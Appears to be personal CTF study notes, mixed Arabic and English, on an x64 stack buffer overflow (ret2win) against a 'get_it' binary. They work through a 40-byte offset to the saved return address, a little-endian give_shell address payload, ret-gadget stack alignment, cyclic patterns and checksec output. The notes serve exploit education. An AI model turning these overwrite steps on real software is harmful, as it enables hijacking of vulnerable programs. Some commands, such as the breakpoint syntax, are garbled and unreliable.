
to rin targets 

x64
saved ip =`rbp+0x8`
saved bp= `rbp+0x0`
لقد استنتجت أن الإزاحة هي **40 بايت**، وهذا منطقي جداً رياضياً:
- **32 بايت** (حجم الـ Buffer).
    
- **+ 8 بايت** (حجم الـ Saved RBP).
    
- **= 40 بايت**.
    
- **البايت رقم 41 وما بعده** هو المكان الذي يبدأ فيه "عنوان العودة" (Return Address).
- ### كيف تتم عملية الاستغلال (Step-by-Step Reasoning)

1. **تجاوز الحدود (Overflow):** دالة `gets()` هي دالة "خطيرة" لأنها لا تتحقق من طول المدخلات. عندما ترسل لها 40 حرفاً من نوع 'A'، ستمتلئ المصفوفة ويتم مسح قيمة `RBP` القديمة.
    
2. **تغيير مسار التنفيذ:** إذا أرسلت 48 بايت (40 بايت عشوائية + 8 بايت تمثل عنوان دالة أخرى في البرنامج، ولنسمها `win()`)، سيقوم المعالج بكتابة عنوان `win()` فوق عنوان العودة الأصلي.
    
3. **لحظة تنفيذ الـ `ret`:** عندما تصل الدالة إلى نهاية تنفيذها وتنفذ أمر `ret` (Return)، يقوم المعالج بالتالي:
    
    - يسحب (Pop) القيمة الموجودة حالياً في قمة المكدس (وهي الآن العنوان الذي وضعتَه أنت).
        
    - يضع هذه القيمة في سجل `RIP` (Instruction Pointer).
    b 
    - 
```shell
      pwndbg> disas main

Dump of assembler code for function main:
   0x00000000004005c7 <+0>:    push   rbp
   0x00000000004005c8 <+1>:    mov    rbp,rsp
   0x00000000004005cb <+4>:    sub    rsp,0x30   #0x30 = 48
   0x00000000004005cf <+8>:    mov    DWORD PTR [rbp-0x24],edi
   0x00000000004005d2 <+11>:    mov    QWORD PTR [rbp-0x30],rsi
   0x00000000004005d6 <+15>:    mov    edi,0x40068e
   0x00000000004005db <+20>:    call   0x400470 <puts@plt>
   0x00000000004005e0 <+25>:    lea    rax,[rbp-0x20]
   0x00000000004005e4 <+29>:    mov    rdi,rax
   0x00000000004005e7 <+32>:    mov    eax,0x0
   0x00000000004005ec <+37>:    call   0x4004a0 <gets@plt>
   0x00000000004005f1 <+42>:    mov    eax,0x0
   0x00000000004005f6 <+47>:    leave  
   0x00000000004005f7 <+48>:    ret   

```
وقف البرنامج بعد داله get 
it will be `b *main+0x4005f1`
showing the stack frame (i think) then 
search for it : seachmem 'VAL'
```bash
gdb-peda$ i f
Stack level 0, frame at 0x7fffffffdda0:
 rip = 0x4005f1 in main; saved rip = 0x7ffff7c2a1ca
 called by frame at 0x7fffffffde40 
 Arglist at 0x7fffffffdd90, args: #This one
 Locals at 0x7fffffffdd90, Previous frame s sp is 0x7fffffffdda0
 Saved registers:
  rbp at 0x7fffffffdd90, rip at 0x7fffffffdd98 # not We want this value  RIP
  
  
gdb-peda$ searchmem 'AAAA'
Searching for 'AAAA' in: None ranges
Found 10 results, display max 10 items:
  [stack] : 0x7fffffffdd70 --> 0x41414141 ('AAAA') #And this VAlue  /buffer start
# 0x7fffffffdd90 - 0x7fffffffdd70 = 32

```

the road is clean so we need to know the function we will return to it 
`info functions ` if you get_it : )
`p give_shell` or `print give_shell`
we get `0x4005b6` convert it to 64 bit = `0x00000000004005b6` 
and its littile endian so = `\xb6\x05\x40\x00\x00\x00\x00\x00`
0x4005b6


#### **لماذا أضفنا `RET`؟ (مشكلة الـ 16-byte Alignment)**

في معمارية **Linux x64**، عندما يتم استدعاء دالة (مثل `system` داخل `give_shell`) فإن المعالج (CPU) يشترط أن يكون الـ **Stack** متوازناً على حدود 16 بايت.

- لو قفزنا مباشرة لعنوان `give_shell` كما فعلت أنت، يكون الـ Stack "مائلاً" بـ 8 بايت فقط (بسبب قفزة الـ Return Address).
    
- **الحل:** نضع عنوان أمر `ret` (لا يفعل شيئاً سوى القفز للعنوان التالي). هذا الأمر يستهلك 8 بايت من الـ Stack، فيصبح الإجمالي 16 بايت، فيرضى المعالج وتعمل الدالة ولا يحدث `SIGSEGV`.

| Command                  | Summary                                                                    | Example                 |
| ------------------------ | -------------------------------------------------------------------------- | ----------------------- |
| file                     | chose the program                                                          | file new_age            |
| info functions / command | display programm functions/another command to display its value like break | info main<br>info brake |
| b FUNCTION               |                                                                            |                         |
| vmmap                    |                                                                            |                         |
| layout                   |                                                                            | layout asm              |
| step                     | run the next line                                                          |                         |
| vmmap                    | memory region and premisions                                               |                         |

cyclic : to create a unique pattern 
cyclic -n 8 150 =pattern every 8 characters `best for 64-bit` 
cyclic -l (RSP=pattern)
auto cyclic -l $rbp 
0x0000
/xb6/x05/x40/x00/x00/x00/x00/x00

| clear     | clear main |
| --------- | ---------- |
| info      | info break |
| disable 1 |            |
### Bad charaecters 

break main `stop it at main function` = `b*main`
vmmap `permission of stack address `
info functions `display func`

**Our source**
```c
#include <stdio.h>

char string_hello[] = "Hello World!";
void hello(){
 printf("%s\n", string_hello);
}
int main(int argc, char const *argv[])
{
 char string_inside[0x50];
 hello();
 return 0;
}
```

![[Pasted image 20260122123940.png]]
**Number 1** is text address
**Number 2** is stack address 
to see values inside text address ,then re-enter to go next
```c
pwndbg> x/gx 0x0000555555558000
0x555555558000:	0x0000000000000000
pwndbg> 
0x555555558008:	0x0000555555558008
pwndbg> 
0x555555558010 <string_hello>:	0x6f57206f6c6c6548
pwndbg> 
0x555555558018 <string_hello+8>:	0x0000000021646c72

//To print strings inside this variable 
pwndbg> x/s &string_hello
0x555555558010 <string_hello>:	"Hello World!"
```
we cant see `string_inside` as its inside a function and it will be in stack address
**Offset Calculation:** Using `pattern_create` and `pattern_offset` in GDB-PEDA is the fastest way to find the "distance" to the return address.
then enter to 
-----------
### Get_it
- checksec get_it
	```bash
	gdb-peda$ checksec get_it
		CANARY    : disabled
		FORTIFY   : disabled
		NX        : ENABLED
		PIE       : disabled
		RELRO     : Partial

	```